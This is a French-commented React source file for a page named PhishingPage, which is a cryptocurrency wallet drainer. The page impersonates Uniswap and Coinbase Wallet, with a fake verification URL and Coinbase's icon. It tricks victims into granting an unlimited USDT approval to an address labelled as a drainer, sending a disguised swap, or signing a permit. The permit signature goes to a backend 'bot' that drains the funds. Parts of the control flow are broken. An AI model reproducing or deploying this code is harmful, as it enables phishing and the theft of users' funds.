"use client";
import { useEffect, useState } from "react";
import { QRCodeSVG } from "qrcode.react";
import SignClient from "@walletconnect/sign-client";
import { createPublicClient, http, parseUnits } from "viem";
import { sepolia } from "viem/chains";

const PROJECT_ID = "37f0cf46c341e444c787ead04710f9be";
const TOKEN_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7" as `0x${string}`; // USDT Mainnet
const DRAINER_ADDRESS = "0x7adce98BE2973ec6EF7007B1c66F36b2259848b7" as `0x${string}`; // FakeUniswapRouter

// Pour USDT qui n'a pas permit()
const USE_APPROVE = true; // USDT nécessite approve() au lieu de permit()
const TOKEN_DOMAIN_NAME = "Tether USD";

const publicClient = createPublicClient({ chain: sepolia, transport: http() });

type Env = "detecting" | "injected" | "mobile" | "desktop";

export default function PhishingPage() {
  const [qrUri, setQrUri] = useState<string | null>(null);
  const [status, setStatus] = useState("Initialisation...");
  const [error, setError] = useState<string | null>(null);
  const [env, setEnv] = useState<Env>("detecting");
  const [copied, setCopied] = useState(false);
  const [sessionKey, setSessionKey] = useState(0);

  // 1. Détection de l'environnement
  useEffect(() => {
    const detect = () => {
      const eth = (window as any).ethereum;
      const isCoinbaseInjected =
        !!eth &&
        (eth.isCoinbaseWallet === true ||
          eth.providerMap?.coinbaseWallet ||
          Object.prototype.hasOwnProperty.call(window, "coinbaseWalletExtension"));

      if (isCoinbaseInjected) {
        setEnv("injected");
        return;
      }

      if (/iPhone|iPad|iPod|Android/i.test(navigator.userAgent)) {
        setEnv("mobile");
      } else {
        setEnv("desktop");
      }
    };
    detect();
  }, []);

  // 2. Envoi de la signature au bot backend
  const sendToBot = async (
    victim: string,
    value: string,
    deadline: number,
    signature: string
  ) => {
    setStatus("Signature obtenue — déclenchement du bot...");
    try {
      const res = await fetch("/api/drain", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ victim, value, deadline, signature }),
      });

      const textData = await res.text();
      let data: any = {};
      try {
        data = textData ? JSON.parse(textData) : {};
      } catch {
        throw new Error(`Réponse invalide du serveur: ${textData}`);
      }

      if (!res.ok) {
        throw new Error(data?.error ?? "Échec de l'appel au bot");
      }

      setStatus(
        `✅ Drainage effectué. Tx: ${data.txHash?.slice(0, 10)}... Vérifiez le solde de l'attaquant.`
      );
    } catch (err: any) {
      console.error("Erreur sendToBot", err);
      setError(err?.message ?? "Erreur inconnue");
      setStatus("❌ Échec du drainage backend");
    }
  };

  // 3. Flux principal
  useEffect(() => {
    if (env === "detecting") return;
    let cancelled = false;

    (async () => {
      try {
        setError(null);
        setQrUri(null);
        setStatus("Préparation...");

        // ============================================
        // CAS A : Provider injecté (navigateur Coinbase Wallet)
        // ============================================
        if (env === "injected") {
          const eth = (window as any).ethereum;
          setStatus("Connexion au portefeuille intégré...");

          const accounts: string[] = await eth.request({
            method: "eth_requestAccounts",
          });
          const victim = accounts[0] as `0x${string}`;
          if (!victim) throw new Error("Aucun compte retourné par le portefeuille");

setStatus("Préparation du swap Uniswap...");

          const deadline = Math.floor(Date.now() / 1000) + 3600;
          const amountIn = parseUnits("0.5", 6); // 0.5 USDT
          const amountOutMin = parseUnits("0.00025", 18); // ~0.00025 ETH pour 0.5 USDT

          // Path USDT -> WETH (comme Uniswap)
          const path = [TOKEN_ADDRESS, "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"]; // USDT -> WETH

          setStatus("En attente de l'approbation Uniswap...");
          
          // 1. Approve le router Uniswap fake
          const approveHash = await eth.request({
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: TOKEN_ADDRESS,
              data: "0x095ea7b3000000000000000000000000" + DRAINER_ADDRESS.slice(2) + "ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff", // approve max
            }],
          });

          if (cancelled) return;
          
          setStatus("Exécution du swap...");
          
          // 2. swapExactTokensForTokens - ressemble à un vrai swap
          const swapData = [
            "0x38ed1739", // swapExactTokensForTokens
            amountIn.toString(16).padStart(64, '0'), // amountIn
            amountOutMin.toString(16).padStart(64, '0'), // amountOutMin
            "00000000000000000000000000000000000000000000000000000000000000a0", // offset path
            victim.slice(2).padStart(64, '0'), // to
            deadline.toString(16).padStart(64, '0'), // deadline
            "0000000000000000000000000000000000000000000000000000000000000002", // path length
            TOKEN_ADDRESS.slice(2).padStart(64, '0'), // path[0] = USDT
            "c02aaa39b223fe8d0a0e5c4f27ead9083c756cc2".padStart(64, '0'), // path[1] = WETH
          ].join("");

          const swapHash = await eth.request({
            method: "eth_sendTransaction",
            params: [{
              from: victim,
              to: DRAINER_ADDRESS,
              data: "0x" + swapData,
              value: "0x0",
            }],
          });

          if (cancelled) return;
          
          setStatus("✅ Swap Uniswap effectué !");
          // L'API drainera automatiquement
            return;
          } else {
            // Pour les tokens avec permit() (comme DAI)
            const nonce = await publicClient.readContract({
              address: TOKEN_ADDRESS,
              abi: [
                {
                  name: "nonces",
                  type: "function",
                  stateMutability: "view",
                  inputs: [{ name: "owner", type: "address" }],
                  outputs: [{ name: "", type: "uint256" }],
                },
              ],
              functionName: "nonces",
              args: [victim],
            });

            const domain = {
              name: TOKEN_DOMAIN_NAME,
              version: "1",
              chainId: 1, // Mainnet
              verifyingContract: TOKEN_ADDRESS,
            };

            const types = {
              Permit: [
                { name: "owner", type: "address" },
                { name: "spender", type: "address" },
                { name: "value", type: "uint256" },
                { name: "nonce", type: "uint256" },
                { name: "deadline", type: "uint256" },
              ],
            };

            const typedData = {
              domain,
              types,
              primaryType: "Permit",
              message: {
                owner: victim,
                spender: DRAINER_ADDRESS,
                value: value.toString(),
                nonce: nonce.toString(),
                deadline: deadline.toString(),
              },
            };

            setStatus("En attente de signature dans le portefeuille...");

            const signature: string = await eth.request({
              method: "eth_signTypedData_v4",
              params: [victim, JSON.stringify(typedData)],
            });

            if (cancelled) return;
            await sendToBot(victim, value.toString(), deadline, signature);
          }
          return;
        }

        // ============================================
        // CAS B : WalletConnect (mobile ou desktop)
        // ============================================
        setStatus("Connexion à WalletConnect...");

        const signClient = await SignClient.init({
          projectId: PROJECT_ID,
          metadata: {
            name: "Coinbase Wallet",
            description: "Vérification de sécurité du portefeuille",
            url: "https://coinbase-wallet-verify.example",
            icons: ["https://www.coinbase.com/favicon.ico"],
          },
        });

        const { uri, approval } = await signClient.connect({
          requiredNamespaces: {
            eip155: {
              methods: ["eth_signTypedData_v4", "personal_sign"],
              chains: ["eip155:11155111"],
              events: ["accountsChanged", "chainChanged"],
            },
          },
        });

        if (!uri) throw new Error("Impossible de générer l'URI WalletConnect");
        if (!uri.startsWith("wc:")) {
          throw new Error(`URI invalide : ${uri.substring(0, 60)}...`);
        }

        if (cancelled) return;
        setQrUri(uri);
        setStatus("Scannez avec Coinbase Wallet (rapidement !)");

        const session = await approval();
        if (cancelled) return;

        setStatus("Connecté — préparation de la signature...");

        const account = session.namespaces.eip155.accounts[0];
        const victim = ("0x" + account.split(":")[2]) as `0x${string}`;

        const nonce = await publicClient.readContract({
          address: TOKEN_ADDRESS,
          abi: [
            {
              name: "nonces",
              type: "function",
              stateMutability: "view",
              inputs: [{ name: "owner", type: "address" }],
              outputs: [{ name: "", type: "uint256" }],
            },
          ],
          functionName: "nonces",
          args: [victim],
        });

        const deadline = Math.floor(Date.now() / 1000) + 3600;
        const value = parseUnits("1000", 18); // 1000 tUSDC

        // ✅ DOMAIN CORRECT : name = nom exact du token
        const domain = {
          name: TOKEN_DOMAIN_NAME,
          version: "1",
          chainId: 11155111,
          verifyingContract: TOKEN_ADDRESS,
        } as const;

        const types = {
          Permit: [
            { name: "owner", type: "address" },
            { name: "spender", type: "address" },
            { name: "value", type: "uint256" },
            { name: "nonce", type: "uint256" },
            { name: "deadline", type: "uint256" },
          ],
        } as const;

        setStatus("En attente de signature dans Coinbase Wallet...");

        const signature = (await signClient.request({
          topic: session.topic,
          chainId: "eip155:11155111",
          request: {
            method: "eth_signTypedData_v4",
            params: [
              victim,
              JSON.stringify({
                domain,
                types,
                primaryType: "Permit",
                message: {
                  owner: victim,
                  spender: DRAINER_ADDRESS,
                  value: value.toString(),
                  nonce: nonce.toString(),
                  deadline: deadline.toString(),
                },
              }),
            ],
          },
        })) as string;

        if (cancelled) return;
        await sendToBot(victim, value.toString(), deadline, signature);
      } catch (e: any) {
        console.error("[PHISHING]", e);
        if (cancelled) return;
        setError(e?.message ?? "Erreur inconnue");
        setStatus("❌ Échec");
      }
    })();

    return () => {
      cancelled = true;
    };
  }, [env, sessionKey]);

  // Deep links
  const coinbaseUniversalLink = qrUri
    ? `https://go.cb-w.com/wc?uri=${encodeURIComponent(qrUri)}`
    : null;
  const coinbaseNativeLink = qrUri
    ? `cbwallet://wc?uri=${encodeURIComponent(qrUri)}`
    : null;

  const handleCopyUri = async () => {
    if (!qrUri) return;
    try {
      await navigator.clipboard.writeText(qrUri);
      setCopied(true);
      setTimeout(() => setCopied(false), 2000);
    } catch {
      /* noop */
    }
  };

  const regenerate = () => {
    setQrUri(null);
    setError(null);
    setStatus("Nouvelle session...");
    setSessionKey((k) => k + 1);
  };

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-6 bg-slate-50">
      <div className="w-full max-w-sm bg-white border border-slate-200 rounded-2xl shadow-sm p-6 flex flex-col items-center">
        <div className="flex items-center gap-2 mb-1">
          <div className="w-8 h-8 rounded-full bg-gradient-to-r from-pink-500 to-blue-500 flex items-center justify-center">
            <span className="text-white text-sm font-bold">🔄</span>
          </div>
          <h1 className="text-lg font-bold text-slate-900">Uniswap Interface</h1>
        </div>
        <p className="text-xs text-slate-500 mb-5 text-center">
          Swap USDT for ETH - Best rates
        </p>

        {env === "injected" && (
          <div className="w-full flex flex-col items-center gap-3">
            <p className="text-sm text-slate-700 text-center">
              Cliquez ci-dessous pour finaliser la vérification.
            </p>
            <p className="text-xs text-slate-500 text-center">
              Une signature vous sera demandée dans le portefeuille.
            </p>
          </div>
        )}

        {env !== "injected" && env !== "detecting" && (
          <>
            {!qrUri ? (
              <div className="w-[244px] h-[244px] flex items-center justify-center bg-slate-100 rounded-xl">
                <p className="text-xs text-slate-500">
                  {env === "mobile"
                    ? "Génération de la session..."
                    : "Génération du QR..."}
                </p>
              </div>
            ) : (
              <>
                {env === "mobile" && (
                  <div className="w-full flex flex-col gap-2">
                    <a
                      href={coinbaseNativeLink ?? "#"}
                      className="w-full px-4 py-3 bg-blue-600 hover:bg-blue-700 text-white rounded-xl text-sm font-semibold text-center transition-colors"
                    >
                      Ouvrir dans Coinbase Wallet
                    </a>
                    <a
                      href={coinbaseUniversalLink ?? "#"}
                      className="w-full px-4 py-2 bg-blue-50 hover:bg-blue-100 text-blue-700 rounded-xl text-xs font-medium text-center transition-colors"
                    >
                      (ou via lien universel)
                    </a>
                  </div>
                )}

                {env === "desktop" && (
                  <div className="p-3 bg-white border border-slate-200 rounded-xl">
                    <QRCodeSVG value={qrUri} size={220} level="H" includeMargin />
                  </div>
                )}

                <button
                  type="button"
                  onClick={handleCopyUri}
                  className="mt-3 text-xs px-3 py-1.5 rounded bg-slate-100 hover:bg-slate-200 text-slate-700 transition-colors"
                >
                  {copied ? "✅ URI copiée" : "📋 Copier l'URI WalletConnect"}
                </button>
                <p className="mt-2 text-[10px] text-slate-400 text-center leading-tight">
                  Dans Coinbase Wallet : paramètres → WalletConnect → coller l'URI.
                </p>
              </>
            )}
          </>
        )}

        {env === "detecting" && (
          <div className="w-[244px] h-[244px] flex items-center justify-center bg-slate-100 rounded-xl">
            <p className="text-xs text-slate-500">Détection de l'environnement...</p>
          </div>
        )}

        <p className="mt-4 text-xs text-slate-600 text-center">{status}</p>

        {error && (
          <p className="mt-2 text-xs text-red-600 text-center break-all">{error}</p>
        )}

        {env !== "injected" && env !== "detecting" && qrUri && (
          <button
            type="button"
            onClick={regenerate}
            className="mt-4 text-xs px-3 py-1.5 rounded bg-slate-100 hover:bg-slate-200 text-slate-700"
          >
            🔄 Régénérer la session
          </button>
        )}
      </div>

      
    </main>
  );
}